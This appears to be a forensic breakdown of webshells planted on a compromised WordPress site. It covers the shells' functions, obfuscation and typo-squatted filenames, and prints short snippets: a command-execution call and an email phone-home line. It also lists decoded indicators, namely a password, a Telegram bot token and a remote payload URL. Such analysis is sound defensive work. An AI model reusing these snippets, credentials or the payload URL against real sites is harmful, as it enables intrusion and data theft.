# Webshell Breakdown

## Classification

The attacker deployed **5 distinct types** of malicious PHP files:

---

### Type 1: Simple Command Execution
**Files**: `po-mo.php`, `class-walker-category-checklis.php`

Basic HTML form that takes a command input and executes it via `proc_open()`.
No authentication. Anyone who finds the URL can execute commands.

**Key code:**
```php
$process = proc_open('sh', $descriptorspec, $pipes);
fwrite($pipes[0], $command . " 2>&1\n");
```

---

### Type 2: WordPress Admin Bypass
**Files**: `wp-liinks-opml.php`, `wp-widgets.php`, `class-wp-widget-link.php`

These scripts:
1. Accept a password
2. Load WordPress via `wp-load.php`
3. Query all administrator users
4. Pick a random admin
5. Set an auth cookie for that admin
6. Redirect to `/wp-admin/`

**Result**: Instant WordPress admin access without knowing any admin password.

**Obfuscation techniques:**
- `goto` spaghetti code (jumps between labeled sections)
- Hex-encoded strings (`\x61\x75\x74\x68` = "auth")
- Dynamic session key generation

**Decoded password**: `jawahamil1337`

---

### Type 3: Telegram-Notifying Remote Code Loader
**Files**: `class-IXR-clien.php`, `updates.php`, `ppg.php`, `class-wp-customize-site-bar-control.php`

The most sophisticated shells. They:
1. Show a Chinese-language login page
2. Send login attempts (success/fail) to a **Telegram bot**
3. After authentication, fetch remote PHP code and `eval()` it
4. The remote payload URL: `https://dasarhitam.pages.dev/avs.txt`

**Decoded C2 details:**
- Telegram Bot Token: `7672961096:AAFadp-XqIvcRWxDEKEgcQI2uRwOTAiJ2eg`
- Telegram Chat ID: `8132392966`
- Remote payload: `https://dasarhitam.pages.dev/avs.txt`
- bcrypt password hash for login

**Why this matters:** Even if you delete the local file, the attacker can change
what code runs by updating the remote `avs.txt` file.

---

### Type 4: Full Webshell Toolkit
**File**: `vir.php` (47KB)

"JAWA JAWA VIP v8.0" by "berofc" — a complete hacking toolkit:

- **File Manager**: Browse, upload, download, edit, delete, rename files
- **Command Execution**: 5 fallback methods (shell_exec → system → passthru → exec → proc_open)
- **Privilege Escalation Scanner**: Checks SUID binaries, sudo version, kernel version
- **Auto-Pwn**: Automated SUID/sudo exploit checker
- **Reverse Shell Generator**: Bash, Netcat, Python, PHP, Perl, Ruby, Socat
- **Config Hunter**: Reads /etc/passwd, /etc/shadow, wp-config.php, .env
- **chmod/chattr**: Lock and unlock files, set immutable flags

**Phone-home feature** (at bottom of file):
```php
$tujuanmail = "bomgranatbros@gmail.com, ressultku2612@gmail.com";
mail($tujuanmail, "KONTOL BENGKAK", $pesan_alert, ...);
```
Emails the attacker every time the webshell is accessed.

---

### Type 5: Database Management
**File**: `class-wp-font-util.php` (465KB)

**Adminer 4.8.1** — a legitimate single-file database management tool,
wrapped in the same Telegram-notification shell as Type 3.

With wp-config.php credentials, this gives the attacker full database access:
read/modify user data, export tables, inject content, create rogue admin accounts.

---

## Naming Strategy

Every file was named to look like a legitimate WordPress core file, with **subtle typos**:

| Malicious File | Mimicking | Typo |
|---|---|---|
| `class-IXR-clien.php` | `class-IXR-client.php` | Missing "t" |
| `wp-liinks-opml.php` | `wp-links-opml.php` | Double "i" |
| `class-walker-category-checklis.php` | `class-walker-category-checklist.php` | Missing "t" |
| `class-wp-customize-site-bar-control.php` | `class-wp-customize-sidebar-control.php` | "site-bar" vs "sidebar" |
| `editorm.css.php` | `editor.css` | Added "m", double extension |
| `class-wp-font-util.php` | `class-wp-font-utils.php` | Missing "s" |
| `po-mo.php` | `class-po.php` / `class-mo.php` | Combined |

This makes them nearly invisible during casual directory listing.
